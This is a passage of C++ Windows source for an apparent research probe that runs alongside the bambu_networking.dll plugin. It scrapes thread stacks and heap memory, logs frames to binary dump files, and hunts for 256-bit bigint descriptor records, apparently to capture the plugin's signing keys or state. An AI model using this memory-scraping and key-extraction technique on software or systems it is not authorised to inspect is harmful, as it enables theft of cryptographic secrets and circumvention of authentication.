        if (!caller_hi) { std::fprintf(stderr, "[exp-probe] no caller table found\n"); }
        if (caller_hi) {
            size_t cn = caller_snap.size();
            int64_t cst = (int64_t)cn + caller_tbl_rel;
            size_t cdb = (size_t)cst + 0x1000;
            if (std::getenv("BBL_EXP_WATCH_DESC") || std::getenv("BBL_EXP_WATCH_JOB") || std::getenv("BBL_EXP_WATCH_TABLE"))
                bbl::aes_tap_set_dctx(caller_hi + (uint64_t)caller_tbl_rel);
            if (std::getenv("BBL_EXP_WATCH_DESC")) {
                int slot = 0;
                if (const char* ws = std::getenv("BBL_EXP_WATCH_SLOT"); ws && ws[0]) slot = std::atoi(ws);
                if (slot >= 0 && slot < 10 && cdb + (size_t)(slot + 1) * 0x120 <= cn) {
                    uint64_t daddr = caller_hi + (uint64_t)caller_tbl_rel + 0x1000 +
                                     (uint64_t)slot * 0x120 + 0x18;
                    bbl::aes_tap_set_dwatch(daddr);
                    std::fprintf(stderr, "[exp-probe] watching descriptor slot%d bigint @0x%llx\n",
                                 slot, (unsigned long long)daddr);
                }
            }
            if (std::getenv("BBL_EXP_WATCH_TABLE")) {
                int idx = 0;
                if (const char* ts = std::getenv("BBL_EXP_WATCH_TABLE"); ts && ts[0]) idx = std::atoi(ts);
                if (idx >= 0 && idx < 16) {
                    uint64_t taddr = caller_hi + (uint64_t)caller_tbl_rel + (uint64_t)idx * 256;
                    bbl::aes_tap_set_dwatch(taddr);
                    std::fprintf(stderr, "[exp-probe] watching table entry%d @0x%llx\n",
                                 idx, (unsigned long long)taddr);
                }
            }
            if (std::getenv("BBL_EXP_WATCH_JOB") && cdb + 16 <= cn) {
                uint64_t permptr = 0;
                std::memcpy(&permptr, caller_snap.data() + cdb + 8, 8);
                if (permptr >= 0x1000000ULL && permptr < 0x7ff000000000ULL) {
                    uint64_t jaddr = permptr + 0x50;
                    bbl::aes_tap_set_dwatch(jaddr);
                    std::fprintf(stderr, "[exp-probe] watching job payload @0x%llx (permptr=0x%llx)\n",
                                 (unsigned long long)jaddr, (unsigned long long)permptr);
                } else {
                    std::fprintf(stderr, "[exp-probe] job permptr invalid 0x%llx\n",
                                 (unsigned long long)permptr);
                }
            }
        }
    }

    std::atomic<bool> frame_stop{false};
    std::atomic<bool> frame_ready{false};
    std::thread frame_thr;
    FILE* frame_file = nullptr;
    if (caller_hi) {
        if (const char* fr = std::getenv("BBL_FRAME_RING"); fr && fr[0]) {
            std::string fp;
            if (const char* dp = std::getenv("BBL_EXP_DUMP"); dp && dp[0]) fp = std::string(dp) + "_frames.bin";
            else fp = "frames.bin";
            frame_file = std::fopen(fp.c_str(), "wb");
            if (frame_file) {
                uint32_t magic = 0x534D5246u; // 'FRMS'
                uint32_t ver = 3;
                std::fwrite(&magic, 1, 4, frame_file);
                std::fwrite(&ver, 1, 4, frame_file);
                std::fflush(frame_file);
                uint64_t cwin_lo = caller_hi > 0x5000 ? caller_hi - 0x5000 : 0;
                uint64_t cwin_hi = caller_hi;
                uint64_t tbl_addr = caller_hi + (uint64_t)caller_tbl_rel;
                uint64_t desc_addr = caller_hi + (uint64_t)caller_tbl_rel + 0x1000;
                bool fast = std::getenv("BBL_FAST_FRAMES") != nullptr;
                bool capall = std::getenv("BBL_CAPTURE_ALL") != nullptr;
                bool narrow = std::getenv("BBL_NARROW") != nullptr;
                uint64_t plug_lo = 0, plug_hi = 0;
                if (HMODULE pm = GetModuleHandleA("bambu_networking.dll")) {
                    MODULEINFO mi{};
                    if (GetModuleInformation(GetCurrentProcess(), pm, &mi, sizeof mi)) {
                        plug_lo = (uint64_t)(uintptr_t)mi.lpBaseOfDll;
                        plug_hi = plug_lo + (uint64_t)mi.SizeOfImage;
                    }
                }
                int refresh_every = 25;
                if (const char* rv = std::getenv("BBL_REFRESH_EVERY")) { int v = std::atoi(rv); if (v > 0) refresh_every = v; }
                std::fprintf(stderr, "[exp-probe] frame ring%s%s -> %s\n", fast ? " (fast)" : "",
                             capall ? " (capture-all)" : "", fp.c_str());
                if (fast) trig_paused.store(true, std::memory_order_relaxed);
                frame_thr = std::thread([&, cwin_lo, cwin_hi, tbl_addr, desc_addr, fast, capall, narrow, plug_lo, plug_hi, refresh_every]() {
                    auto read_region = [](uint64_t addr, uint8_t* out, size_t len) -> size_t {
                        size_t off = 0;
                        while (off < len) {
                            uint64_t va = addr + off;
                            size_t to_page = 4096 - (size_t)(va & 4095);
                            size_t chunk = std::min<size_t>(to_page, len - off);
                            MEMORY_BASIC_INFORMATION mbi{};
                            if (!VirtualQuery((LPCVOID)(uintptr_t)va, &mbi, sizeof mbi)) break;
                            if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS))) break;
                            if (!(mbi.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY |
                                                 PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY))) break;
                            if (!safe_copy(out + off, (const void*)(uintptr_t)va, chunk)) break;
                            off += chunk;
                        }
                        return off;
                    };
                    auto read_stack_full = [&](uint64_t lo, uint64_t hi, std::vector<uint8_t>& out) -> size_t {
                        if (hi <= lo) return 0;
                        size_t sz = (size_t)(hi - lo);
                        out.assign(sz, 0);
                        size_t copied = 0;
                        for (uint64_t va = lo; va < hi; va += 4096) {
                            size_t chunk = std::min<size_t>(4096, hi - va);
                            MEMORY_BASIC_INFORMATION mbi{};
                            if (!VirtualQuery((LPCVOID)(uintptr_t)va, &mbi, sizeof mbi)) continue;
                            if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS))) continue;
                            if (!(mbi.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY |
                                                 PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY))) continue;
                            if (safe_copy(out.data() + (va - lo), (const void*)(uintptr_t)va, chunk)) copied += chunk;
                        }
                        return copied;
                    };
                    long frames = 0;
                    if (!fast) {
                        const size_t FLEN = 0x2000;
                        std::vector<uint8_t> pb(FLEN);
                        std::vector<uint8_t> tbl(4096);
                        while (!frame_stop.load(std::memory_order_relaxed)) {
                            auto ts = enumerate_thread_stacks();
                            for (const auto& t : ts) {
                                if (!t.ok || t.stack.size < 8192) continue;
                                if (t.stack.hi == caller_hi) continue;
                                if (t.tid == GetCurrentThreadId()) continue;
                                uint64_t start = t.rsp > 0x100 ? t.rsp - 0x100 : t.rsp;
                                std::fill(pb.begin(), pb.end(), 0);
                                size_t got = read_region(start, pb.data(), FLEN);
                                if (got < 0x400) continue;
                                bool ref = false;
                                size_t scan = std::min<size_t>(got, 0x1800);
                                for (size_t off = 0; off + 8 <= scan; off += 8) {
                                    uint64_t q = 0; std::memcpy(&q, pb.data() + off, 8);
                                    if (q >= cwin_lo && q < cwin_hi) { ref = true; break; }
                                }
                                if (!ref) continue;
                                std::fill(tbl.begin(), tbl.end(), 0);
                                read_region(tbl_addr, tbl.data(), 4096);
                                uint32_t rm = 0x314D5246u; // 'FRM1'
                                std::fwrite(&rm, 1, 4, frame_file);
                                std::fwrite(&t.tid, 1, 4, frame_file);
                                std::fwrite(&t.rsp, 1, 8, frame_file);
                                std::fwrite(&t.stack.hi, 1, 8, frame_file);
                                uint32_t gl = (uint32_t)got;
                                std::fwrite(&gl, 1, 4, frame_file);
                                std::fwrite(pb.data(), 1, FLEN, frame_file);
                                std::fwrite(tbl.data(), 1, 4096, frame_file);
                                std::fflush(frame_file);
                                ++frames;
                                if (frames >= 1200) { frame_stop.store(true, std::memory_order_relaxed); break; }
                            }
                            sleep_us_precise(750);
                        }
                    } else {
                        const size_t WLEN = 0x1f00;
                        struct FrameCand { uint32_t tid; uint64_t hi; uint64_t lo; size_t size; uint64_t rsp; uint64_t rip; bool active; };
                        struct PendingFrame { uint32_t tid; uint64_t hi; uint64_t start; uint32_t got; std::vector<uint8_t> data; };
                        std::vector<FrameCand> cands;
                        std::vector<PendingFrame> pending;
                        auto refresh = [&]() {
                            std::unordered_set<uint32_t> known_tids;
                            if (capall) for (const auto& c : cands) known_tids.insert(c.tid);
                            auto ts = enumerate_thread_stacks(capall ? &known_tids : nullptr);
                            if (capall) {
                                std::vector<FrameCand> nc;
                                for (const auto& t : ts) {
                                    if (!t.ok || t.stack.size < 8192) continue;
                                    if (t.stack.hi == caller_hi) continue;
                                    if (t.tid == GetCurrentThreadId()) continue;
                                    bool active = false;
                                    bool seen = false;
                                    for (const auto& c : cands) if (c.tid == t.tid) { active = c.active; seen = true; break; }
                                    if (!seen && narrow && !cands.empty()) {
                                        active = true;
                                        if (t.snap_got >= 0x100) {
                                            pending.push_back({t.tid, t.stack.hi, t.snap_start, (uint32_t)t.snap_got, t.snap});
                                        }
                                        for (const auto& ss : t.snap_steps) {
                                            if (ss.got >= 0x100)
                                                pending.push_back({t.tid, t.stack.hi, ss.start, (uint32_t)ss.got, ss.data});
                                        }
                                    }
                                    nc.push_back({t.tid, t.stack.hi, t.stack.lo, t.stack.size, t.rsp, t.rip, active});
                                }
                                cands.swap(nc);
                            } else {
                                for (const auto& t : ts) {
                                    if (!t.ok || t.stack.size < 8192) continue;
                                    if (t.stack.hi == caller_hi) continue;
                                    if (t.tid == GetCurrentThreadId()) continue;
                                    bool have = false;
                                    for (auto& c : cands) if (c.hi == t.stack.hi) { c.tid = t.tid; c.lo = t.stack.lo; c.size = t.stack.size; c.rsp = t.rsp; c.rip = t.rip; have = true; break; }
                                    if (!have) cands.push_back({t.tid, t.stack.hi, t.stack.lo, t.stack.size, t.rsp, t.rip, false});
                                }
                            }
                        };
                        if (narrow && std::getenv("BBL_HOOK_THREADS")) install_thread_hook();
                        refresh();
                        frame_ready.store(true, std::memory_order_relaxed);
                        std::vector<uint8_t> buf(WLEN);
                        std::vector<uint8_t> tbl(4096);
                        std::vector<uint8_t> descbuf(10 * 0x120);
                        std::unordered_map<uint32_t, uint32_t> last_seen;
                        int prev_complete = -1;
                        std::vector<uint64_t> active_his;
                        bool fresh_armed = false;
                        uint32_t pause_until = 0;
                        uint32_t epoch = 0;
                        int freq = narrow ? 0 : 400;
                        if (const char* fe = std::getenv("BBL_FAST_US")) { int v = std::atoi(fe); if (v >= 0) freq = v; }
                        if (const char* ne = std::getenv("BBL_NARROW_US")) { int v = std::atoi(ne); if (v >= 0) freq = v; }
                        long maxframes = capall ? 60000 : 12000;
                        if (const char* mf = std::getenv("BBL_FAST_MAX")) { long v = std::atol(mf); if (v > 0) maxframes = v; }
                        long maxepochs = 0; if (const char* me = std::getenv("BBL_MAX_EPOCHS")) { long v = std::atol(me); if (v > 0) maxepochs = v; }
                        long stack_snaps = 0;
                        uint64_t prev_tbl_sig = 0;
                        uint32_t force_scan_until = 0;
                        std::vector<uint8_t> prev_desc;
                        while (!frame_stop.load(std::memory_order_relaxed)) {
                            if (capall && epoch > 0 && (epoch % refresh_every == 0 || epoch <= force_scan_until)) refresh();
                            std::fill(tbl.begin(), tbl.end(), 0);
                            size_t readlen = (capall && narrow && epoch > 0) ? 1024u : 4096u;
                            size_t tg = read_region(tbl_addr, tbl.data(), readlen);
                            bool tbl_changed = false;
                            if (capall) {
                                uint64_t sig = 1469598103934665603ULL;
                                size_t hn = std::min<size_t>(tg, 1024);
                                for (size_t i = 0; i < hn; ++i) { sig ^= tbl[i]; sig *= 1099511628211ULL; }
                                if (sig != prev_tbl_sig) {
                                    tbl_changed = true;
                                    if (narrow && readlen < 4096) {
                                        std::fill(tbl.begin() + 1024, tbl.end(), 0);
                                        read_region(tbl_addr, tbl.data(), 4096);
                                    }
                                    if (prev_tbl_sig != 0) {
                                        force_scan_until = epoch + (narrow ? 2u : 10u);
                                        refresh();
                                    }
                                    prev_tbl_sig = sig;
                                }
                            }
                            if (capall && !pending.empty()) {
                                for (const auto& pf : pending) {
                                    uint32_t fm = 0x31465246u; // 'FFR1'
                                    std::fwrite(&fm, 1, 4, frame_file);
                                    std::fwrite(&epoch, 1, 4, frame_file);
                                    std::fwrite(&pf.tid, 1, 4, frame_file);
                                    std::fwrite(&pf.hi, 1, 8, frame_file);
                                    std::fwrite(&pf.start, 1, 8, frame_file);
                                    std::fwrite(&pf.got, 1, 4, frame_file);
                                    if (pf.got) std::fwrite(pf.data.data(), 1, pf.got, frame_file);
                                    last_seen[pf.tid] = epoch;
                                    ++frames;
                                    if (frames >= maxframes) { frame_stop.store(true, std::memory_order_relaxed); break; }
                                }
                                pending.clear();
                            }
                            bool epoch_hdr = false;
                            if (capall) {
                                epoch_hdr = true;
                                if (!narrow || tbl_changed || epoch == 0) {
                                    uint32_t em = 0x48435045u; // 'EPCH'
                                    std::fwrite(&em, 1, 4, frame_file);
                                    std::fwrite(&epoch, 1, 4, frame_file);
                                    std::fwrite(tbl.data(), 1, 4096, frame_file);
                                }
                                std::fill(descbuf.begin(), descbuf.end(), 0);
                                size_t dg = read_region(desc_addr, descbuf.data(), descbuf.size());
                                bool desc_changed = prev_desc.empty() || dg != descbuf.size() ||
                                                    std::memcmp(prev_desc.data(), descbuf.data(), descbuf.size()) != 0;
                                if (!narrow || desc_changed || epoch == 0) {
                                    uint32_t dm = 0x43534544u; // 'DESC'
                                    uint32_t dz = (uint32_t)dg;
                                    std::fwrite(&dm, 1, 4, frame_file);
                                    std::fwrite(&epoch, 1, 4, frame_file);
                                    std::fwrite(&dz, 1, 4, frame_file);
                                    if (dg) std::fwrite(descbuf.data(), 1, dg, frame_file);
                                }
                                prev_desc = descbuf;
                                int comp = -1;
                                if (dg == descbuf.size()) {
                                    comp = 0;
                                    for (int j = 0; j < 10; ++j) {
                                        const uint8_t* s = descbuf.data() + (size_t)j * 0x120;
                                        uint32_t lo = 0, hi_ = 0, cnt = 0;
                                        std::memcpy(&lo, s + 0x10, 4);
                                        std::memcpy(&hi_, s + 0x14, 4);
                                        std::memcpy(&cnt, s + 0x118, 4);
                                        bool nz = false;
                                        for (int k = 0; k < 256; ++k) if (s[0x18 + k]) { nz = true; break; }
                                        if (lo < 10 && (hi_ == 128 || hi_ == 512) && cnt == 1 && nz) ++comp;
                                    }
                                }
                                bool sign_done = (comp < 0 || comp < prev_complete) && prev_complete >= 8;
                                if ((comp == 10 && prev_complete < 10) || sign_done) {
                                    int snapped = 0;
                                    for (const auto& kv : last_seen) {
                                        if (epoch - kv.second > 350) continue;
                                        uint32_t tid = kv.first;
                                        FrameCand* pc = nullptr;
                                        for (auto& c : cands) if (c.tid == tid) { pc = &c; break; }
                                        if (!pc || pc->size < 8192) continue;
                                        size_t cap = std::min<size_t>(pc->size, 4u << 20);
                                        uint64_t clo = pc->lo;
                                        uint64_t chi = clo + (uint64_t)cap;
                                        std::vector<uint8_t> sb;
                                        read_stack_full(clo, chi, sb);
                                        uint32_t sm = 0x314B5453u; // 'STK1'
                                        uint32_t sz = (uint32_t)sb.size();
                                        std::fwrite(&sm, 1, 4, frame_file);
                                        std::fwrite(&epoch, 1, 4, frame_file);
                                        std::fwrite(&tid, 1, 4, frame_file);
                                        std::fwrite(&clo, 1, 8, frame_file);
                                        std::fwrite(&chi, 1, 8, frame_file);
                                        std::fwrite(&sz, 1, 4, frame_file);
                                        std::fwrite(sb.data(), 1, sz, frame_file);
                                        ++snapped;
                                    }
                                    ++stack_snaps;
                                    std::fprintf(stderr, "[exp-probe] descriptor complete at epoch %u: full stacks=%d\n", epoch, snapped);
                                }
                                prev_complete = comp;
                            } else {
                                if (!fresh_armed && active_his.size() >= 4 && pause_until == 0) {
                                    pause_until = epoch + 20;
                                    trig_paused.store(true, std::memory_order_relaxed);
                                    std::fprintf(stderr, "[exp-probe] frame sampler pausing trigger at epoch %u\n", epoch);
                                }
                                if (pause_until && epoch >= pause_until && !fresh_armed) {
                                    trig_paused.store(false, std::memory_order_relaxed);
                                    fresh_armed = true;
                                    pause_until = 0;
                                    std::fprintf(stderr, "[exp-probe] frame sampler resuming trigger at epoch %u\n", epoch);
                                }
                            }
                            bool rescan = active_his.size() < 4 || (epoch % 20 == 0);
                            bool scan_all = capall && (epoch % refresh_every == 0 || epoch <= force_scan_until);
                            for (auto& c : cands) {
                                uint64_t hi = c.hi;
                                uint64_t start = 0;
                                size_t want = WLEN;
                                bool narrow_cap = false;
                                if (capall) {
                                    if (!c.active && !scan_all) continue;
                                    if (!c.rsp || c.rsp >= hi) continue;
                                    if (narrow && c.active) {
                                        start = c.rsp + 0x10d0;
                                        if (start >= hi) continue;
                                        want = 0x240;
                                        if (hi > start && hi - start < want) want = (size_t)(hi - start);
                                        if (want < 0x100) continue;
                                        narrow_cap = true;
                                    } else {
                                        start = c.rsp > 0x100 ? c.rsp - 0x100 : c.rsp;
                                        if (hi > start && hi - start < want) want = (size_t)(hi - start);
                                        if (want < 0x800) continue;
                                    }
                                } else {
                                    if (!rescan) {
                                        bool act = false;
                                        for (uint64_t a : active_his) if (a == hi) { act = true; break; }
                                        if (!act) continue;
                                    }
                                    start = hi > 0x2200 ? hi - 0x2200 : 0;
                                }
                                std::fill(buf.begin(), buf.end(), 0);
                                size_t got = read_region(start, buf.data(), want);
                                if (narrow_cap ? (got < 0x100) : (got < 0x800)) continue;
                                bool ref = false;
                                if (!narrow_cap) {
                                    size_t scan = std::min<size_t>(got, capall ? got : 0x1800);
                                    for (size_t off = 0; off + 8 <= scan; off += 8) {
                                        uint64_t q = 0; std::memcpy(&q, buf.data() + off, 8);
                                        if (q >= cwin_lo && q < cwin_hi) { ref = true; break; }
                                    }
                                }
                                if (capall) {
                                    if (ref) c.active = true;
                                    if (!c.active) continue;
                                } else if (!ref) continue;
                                bool known = false;
                                for (uint64_t a : active_his) if (a == hi) { known = true; break; }
                                if (!known) active_his.push_back(hi);
                                if (!epoch_hdr) {
                                    uint32_t em = 0x48435045u; // 'EPCH'
                                    std::fwrite(&em, 1, 4, frame_file);
                                    std::fwrite(&epoch, 1, 4, frame_file);
                                    std::fwrite(tbl.data(), 1, 4096, frame_file);
                                    epoch_hdr = true;
                                }
                                uint32_t fm = 0x31465246u; // 'FFR1'
                                std::fwrite(&fm, 1, 4, frame_file);
                                std::fwrite(&epoch, 1, 4, frame_file);
                                std::fwrite(&c.tid, 1, 4, frame_file);
                                std::fwrite(&hi, 1, 8, frame_file);
                                std::fwrite(&start, 1, 8, frame_file);
                                uint32_t gl = (uint32_t)got;
                                std::fwrite(&gl, 1, 4, frame_file);
                                std::fwrite(buf.data(), 1, got, frame_file);
                                last_seen[c.tid] = epoch;
                                ++frames;
                                if (frames >= maxframes) { frame_stop.store(true, std::memory_order_relaxed); break; }
                            }
                            if (epoch % 20 == 0) std::fflush(frame_file);
                            ++epoch;
                            if (maxepochs && epoch >= (uint32_t)maxepochs) frame_stop.store(true, std::memory_order_relaxed);
                            sleep_us_precise(freq);
                        }
                    }
                    std::fflush(frame_file);
                    std::fprintf(stderr, "[exp-probe] frame ring captured=%ld\n", frames);
                });
            }
        }
    }

    if (frame_file && std::getenv("BBL_FAST_FRAMES")) {
        auto wt0 = std::chrono::steady_clock::now();
        while (!frame_ready.load(std::memory_order_relaxed) &&
               std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now() - wt0).count() < 2000) {
            std::this_thread::sleep_for(std::chrono::milliseconds(1));
        }
        trig_paused.store(false, std::memory_order_relaxed);
    }

    // Phase 2: wait for all 10 descriptor slots to complete.
    int max_complete = 0;
    std::vector<uint8_t> complete_snap;
    int64_t complete_tbl_rel = 0;
    if (caller_hi) {
        auto t0 = std::chrono::steady_clock::now();
        long tries = 0, valid_hits = 0;
        while (std::chrono::duration_cast<std::chrono::milliseconds>(
                   std::chrono::steady_clock::now() - t0).count() < seconds * 1000) {
            std::vector<uint8_t> buf;
            if (!read_stack_top(caller_hi, MAX_TOP, buf)) continue;
            ++tries;
            int64_t rel = 0;
            if (!find_table_in(buf, &rel, bnctx)) continue;
            ++valid_hits;
            size_t n = buf.size(), st = n + rel, db = st + 0x1000;
            int complete = 0;
            if (db + 10 * 0x120 <= n) {
                for (int j = 0; j < 10; ++j) {
                    const uint8_t* s = buf.data() + db + (size_t)j * 0x120;
                    uint32_t lo = 0, hi_ = 0, cnt = 0;
                    std::memcpy(&lo, s + 0x10, 4); std::memcpy(&hi_, s + 0x14, 4); std::memcpy(&cnt, s + 0x118, 4);
                    bool nz = false; for (int k = 0; k < 256; ++k) if (s[0x18 + k]) { nz = true; break; }
                    if (lo < 10 && (hi_ == 128 || hi_ == 512) && cnt == 1 && nz) ++complete;
                }
            }
            if (complete > max_complete) {
                max_complete = complete; complete_snap = buf; complete_tbl_rel = rel;
                std::fprintf(stderr, "[exp-probe] caller update: tbl_rel=%lld complete=%d tries=%ld valid=%ld\n",
                             (long long)rel, complete, tries, valid_hits);
            }
            if (complete == 10) break;
            sleep_us_precise(300);
        }
        std::fprintf(stderr, "[exp-probe] caller scan done: tries=%ld max_complete=%d tbl_rel=%lld\n",
                     tries, max_complete, (long long)complete_tbl_rel);
    }

    if (max_complete == 10 && !complete_snap.empty()) {
        size_t n = complete_snap.size(), st = n + complete_tbl_rel, db = st + 0x1000;
        std::vector<std::vector<uint8_t>> finals;
        for (int j = 0; j < 10; ++j) {
            const uint8_t* s = complete_snap.data() + db + (size_t)j * 0x120;
            uint32_t cnt = 0; std::memcpy(&cnt, s + 0x118, 4);
            if (cnt == 1) finals.push_back(std::vector<uint8_t>(s + 0x18, s + 0x118));
        }
        std::vector<std::vector<uint8_t>> finals_rev;
        for (const auto& v : finals) finals_rev.emplace_back(v.rbegin(), v.rend());

        uint64_t matched_hbase = 0;
        size_t matched_hsize = 0;
        std::vector<uint32_t> matched_offsets;
        struct MatchedRegion { uint64_t base; size_t size; std::vector<uint32_t> offs; int matches; };
        std::vector<MatchedRegion> matched_regions;
        {
            SYSTEM_INFO mi{}; GetSystemInfo(&mi);
            uintptr_t a = 0, maxA = (uintptr_t)mi.lpMaximumApplicationAddress;
            MEMORY_BASIC_INFORMATION mbi{};
            int regions_scanned = 0;
            while (a < maxA && VirtualQuery((void*)a, &mbi, sizeof mbi)) {
                uintptr_t rb = (uintptr_t)mbi.BaseAddress; size_t rs = mbi.RegionSize;
                bool readable_prot = mbi.State == MEM_COMMIT &&
                    !(mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) &&
                    (mbi.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY |
                                    PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE));
                bool in_caller = (rb <= caller_hi && rb + rs >= caller_hi - 0x5000);
                if (readable_prot && !in_caller && rs >= 256 && rs <= (size_t)256 * 1024 * 1024) {
                    std::vector<uint8_t> rbuf(rs);
                    if (safe_copy(rbuf.data(), (void*)rb, rs)) {
                        ++regions_scanned;
                        int region_matches = 0;
                        std::vector<uint32_t> roffs;
                        for (size_t j = 0; j < finals.size(); ++j) {
                            const auto& needle = finals[j];
                            for (size_t off = 0; off + 256 <= rs; off += 4) {
                                if (std::memcmp(rbuf.data() + off, needle.data(), 256) == 0) {
                                    ++region_matches; roffs.push_back((uint32_t)off);
                                } else if (std::memcmp(rbuf.data() + off, finals_rev[j].data(), 256) == 0) {
                                    ++region_matches; roffs.push_back((uint32_t)off);
                                }
                            }
                        }
                        if (region_matches > 0) {
                            std::fprintf(stderr, "[exp-probe] matched region base=0x%llx size=%zu matches=%d\n",
                                         (unsigned long long)rb, rs, region_matches);
                            std::sort(roffs.begin(), roffs.end());
                            roffs.erase(std::unique(roffs.begin(), roffs.end()), roffs.end());
                            matched_regions.push_back({(uint64_t)rb, rs, std::move(roffs), region_matches});
                            if (const char* dp = std::getenv("BBL_EXP_DUMP"); dp && dp[0]) {
                                static int hidx = 0;
                                char hp[1024]; std::snprintf(hp, sizeof hp, "%s_heap%d.bin", dp, hidx++);
                                if (FILE* hf = std::fopen(hp, "wb")) {
                                    std::fwrite(rbuf.data(), 1, rs, hf); std::fclose(hf);
                                    std::fprintf(stderr, "[exp-probe] dumped heap region -> %s\n", hp);
                                }
                            }
                        }
                    }
                }
                a = rb + rs; if (rs == 0) break;
            }
            std::fprintf(stderr, "[exp-probe] memory scan regions=%d\n", regions_scanned);
            if (!matched_regions.empty()) {
                size_t best = 0;
                for (size_t i = 1; i < matched_regions.size(); ++i)
                    if (matched_regions[i].matches > matched_regions[best].matches) best = i;
                matched_hbase = matched_regions[best].base;
                matched_hsize = matched_regions[best].size;
                matched_offsets = std::move(matched_regions[best].offs);
                std::fprintf(stderr, "[exp-probe] chose matched region base=0x%llx matches=%d unique=%zu\n",
                             (unsigned long long)matched_hbase, matched_regions[best].matches, matched_offsets.size());
            }
        }
        matched_offsets.erase(std::unique(matched_offsets.begin(), matched_offsets.end()), matched_offsets.end());
        std::fprintf(stderr, "[exp-probe] matched offsets=%zu\n", matched_offsets.size());
        // Find contiguous stride-272 clusters (heap bigint records) and expand each
        // by up to 4 records on both sides to include inactive streams.
        std::vector<uint32_t> record_offsets;
        for (size_t i = 0; i < matched_offsets.size(); ) {
            size_t j = i;
            while (j + 1 < matched_offsets.size() &&
                   matched_offsets[j + 1] == matched_offsets[j] + 272) ++j;
            if (j > i) {
                uint32_t first = matched_offsets[i], last = matched_offsets[j];
                uint32_t lo = first >= 4 * 272 ? first - 4 * 272 : 0;
                uint32_t hi = std::min<uint32_t>((uint32_t)matched_hsize - 256, last + 4 * 272);
                for (uint32_t x = lo; x <= hi; x += 272) record_offsets.push_back(x);
            }
            i = j + 1;
        }
        if (record_offsets.empty()) record_offsets = matched_offsets;
        std::sort(record_offsets.begin(), record_offsets.end());
        record_offsets.erase(std::unique(record_offsets.begin(), record_offsets.end()), record_offsets.end());
        std::fprintf(stderr, "[exp-probe] record offsets expanded=%zu first=%u last=%u\n",
                     record_offsets.size(),
                     record_offsets.empty() ? 0u : record_offsets.front(),
                     record_offsets.empty() ? 0u : record_offsets.back());

        // Freeze triggers briefly, start the stream recorder, then resume
        // signing so the captured sign begins from its reset state.
        trig_paused.store(true, std::memory_order_relaxed);
        constexpr size_t PTR_MAX = 320;
        using PFrame = std::vector<std::array<uint8_t,256>>;
        std::mutex pmu;
        std::vector<uint64_t> ptrs;
        constexpr size_t FRAME_MAX = 12000;
        std::vector<PFrame> hframes;
        hframes.reserve(FRAME_MAX);
        std::atomic<uint32_t> frame_cursor{0};
        std::atomic<bool> rec_stop{false};
        auto discover_ptrs = [&](const std::vector<uint8_t>& cbuf) {
            std::vector<uint64_t> local;
            auto in_stack_range = [&](uint64_t q) {
                for (const auto& st : stacks) if (q >= st.lo && q < st.hi) return true;
                return false;
            };
            for (size_t off = 0; off + 8 <= cbuf.size(); off += 8) {
                uint64_t q = 0; std::memcpy(&q, cbuf.data() + off, 8);
                if (q < 0x10000000000ULL || q >= 0x7ff000000000ULL) continue;
                if (in_stack_range(q)) continue;
                MEMORY_BASIC_INFORMATION mbi{};
                if (!VirtualQuery((LPCVOID)(uintptr_t)q, &mbi, sizeof mbi)) continue;
                if (mbi.State != MEM_COMMIT || !(mbi.Type & (MEM_PRIVATE | MEM_MAPPED))) continue;
                if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) continue;
                if (mbi.Protect & PAGE_EXECUTE) continue;
                local.push_back(q);
            }
            std::lock_guard<std::mutex> lk(pmu);
            for (uint64_t q : local) {
                if (ptrs.size() >= PTR_MAX) break;
                if (std::find(ptrs.begin(), ptrs.end(), q) == ptrs.end()) ptrs.push_back(q);
            }
        };
        std::thread recorder([&]() {
            while (!rec_stop.load(std::memory_order_relaxed) && hframes.size() < FRAME_MAX) {
                std::vector<uint64_t> ap;
                { std::lock_guard<std::mutex> lk(pmu); ap = ptrs; }
                PFrame vals(PTR_MAX);
                for (auto& v : vals) v.fill(0);
                for (size_t k = 0; k < ap.size() && k < PTR_MAX; ++k)
                    safe_copy(vals[k].data(), (const void*)(uintptr_t)ap[k], 256);
                hframes.push_back(std::move(vals));
                frame_cursor.store((uint32_t)hframes.size(), std::memory_order_relaxed);
                sleep_us_precise(300);
            }
            rec_stop.store(true, std::memory_order_relaxed);
        });

        std::unordered_set<uint64_t> arrays_seen;
        int seed_count = 0;
        auto discover_active_array = [&](bool seed) {
            SYSTEM_INFO mi{}; GetSystemInfo(&mi);
            uintptr_t a = 0, maxA = (uintptr_t)mi.lpMaximumApplicationAddress;
            MEMORY_BASIC_INFORMATION mbi{};
            while (a < maxA && VirtualQuery((void*)a, &mbi, sizeof mbi)) {
                uintptr_t rb = (uintptr_t)mbi.BaseAddress; size_t rs = mbi.RegionSize;
                bool rp = mbi.State == MEM_COMMIT && mbi.Type == MEM_PRIVATE &&
                          !(mbi.Protect & (PAGE_GUARD|PAGE_NOACCESS)) &&
                          (mbi.Protect & (PAGE_READWRITE|PAGE_WRITECOPY|PAGE_EXECUTE_READWRITE));
                if (rp && rs >= 65536 && rs <= 16*1024*1024) {
                    std::vector<uint8_t> buf(rs);
                    if (safe_copy(buf.data(), (const void*)rb, rs)) {
                        for (size_t o = 0; o + 16 + 4*272 <= rs; o += 16) {
                            const uint8_t* h = buf.data() + o;
                            if (h[13] != 0 || h[14] != 0 || (h[15] & 0xE0) != 0x80) continue;
                            bool chain = true;
                            for (int k = 1; k < 4; ++k) {
                                const uint8_t* hh = buf.data() + o + (size_t)k*272;
                                if (hh[13] != (uint8_t)k || hh[14] != 0 || (hh[15] & 0xE0) != 0x80) { chain=false; break; }
                            }
                            if (!chain) continue;
                            uint64_t key = rb + o;
                            if (!arrays_seen.insert(key).second) continue;
                            if (seed) { ++seed_count; continue; }
                            int nzero = 0, none = 0, nchanged = 0;
                            for (int i = 0; i < 16; ++i) {
                                const uint8_t* pl = buf.data() + o + 16 + (size_t)i * 272;
                                bool z = true, one = (pl[0] == 1);
